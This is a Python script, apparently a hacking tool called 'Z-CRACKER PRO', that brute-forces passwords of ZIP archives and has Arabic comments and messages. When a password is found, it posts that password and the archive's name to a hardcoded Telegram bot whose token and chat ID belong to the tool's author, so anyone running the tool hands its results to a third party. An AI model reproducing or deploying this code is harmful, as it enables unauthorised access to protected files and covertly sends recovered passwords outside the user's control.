import zipfile
import itertools
import string
import time
import sys
import requests

# --- إعدادات الهوية الخاصة بك ---
OWNER = "HACKER SPIDEY X CHEAT"
CHANNEL = "https://t.me/+eOZ4XYqJJ-tiOTNk"
BOT_TOKEN = "8534444366:AAEuwbfBDYQXo5SgFsaDMlQmUI2tlpPVJEE"
CHAT_ID = "8316410668"
# ----------------------------------------------

def logo():
    # تمت إزالة النصوص العادية من داخل الأقواس لتجنب الخطأ
    print(f"""
\033[1;31m
      💀  Z-CRACKER PRO - ULTIMATE EDITION  💀
      ----------------------------------------
               _____  _    _  _____ 
              |__  / | |  | ||  __ \ 
                / /  | |__| || |__) |
               / /_  |  __  ||  ___/ 
              /____| |_|  |_||_|     
                                     
      [👤] DEV: {OWNER}
      [📢] CHANNEL: {CHANNEL}
      [🤖] BOT: @SPIDEY_1_BOT
      ----------------------------------------
\033[0m""")

def send_to_telegram(password, zip_name):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    message = (f"🔱 **تـم كـسـر الـتـشـفـيـر بـنـجـاح!** 💀\n\n"
               f"📂 الملف: `{zip_name}`\n"
               f"🔑 كلمة المرور: `{password}`\n\n"
               f"👤 المبرمج: {OWNER}\n"
               f"📢 القناة: {CHANNEL}")
    payload = {"chat_id": CHAT_ID, "text": message, "parse_mode": "Markdown"}
    try:
        requests.post(url, data=payload)
        print("\n\033[1;32m[📢] تم إرسال كلمة المرور إلى تلجرام بنجاح!\033[0m")
    except:
        print("\n\033[1;31m[!] فشل الإرسال، تحقق من الإنترنت.\033[0m")

def crack_engine(zip_path, min_l, max_l):
    if not zipfile.is_zipfile(zip_path):
        print("\033[1;31m[!] خطأ: الملف ليس ZIP.\033[0m")
        return

    chars = string.ascii_letters + string.digits + "@#$%"
    zip_file = zipfile.ZipFile(zip_path)
    count = 0
    
    print(f"[*] بدء الهجوم على: {zip_path} ...")
    
    for length in range(int(min_l), int(max_l) + 1):
        for guess in itertools.product(chars, repeat=length):
            password = "".join(guess)
            count += 1
            
            if count % 1000 == 0:
                sys.stdout.write(f"\r[*] فحص: {count} | الكلمة: {password}")
                sys.stdout.flush()

            try:
                zip_file.extractall(pwd=password.encode())
                print(f"\n\n\033[1;32m[✔] تـم الاختراق! الكلمة: {password}\033[0m")
                send_to_telegram(password, zip_path)
                return
            except:
                continue

if __name__ == "__main__":
    logo()
    target = input("[?] مسار ملف الـ ZIP: ")
    min_len = input("[?] أقل طول للكلمة: ")
    max_len = input("[?] أقصى طول للكلمة: ")
    crack_engine(target, min_len, max_len)
              
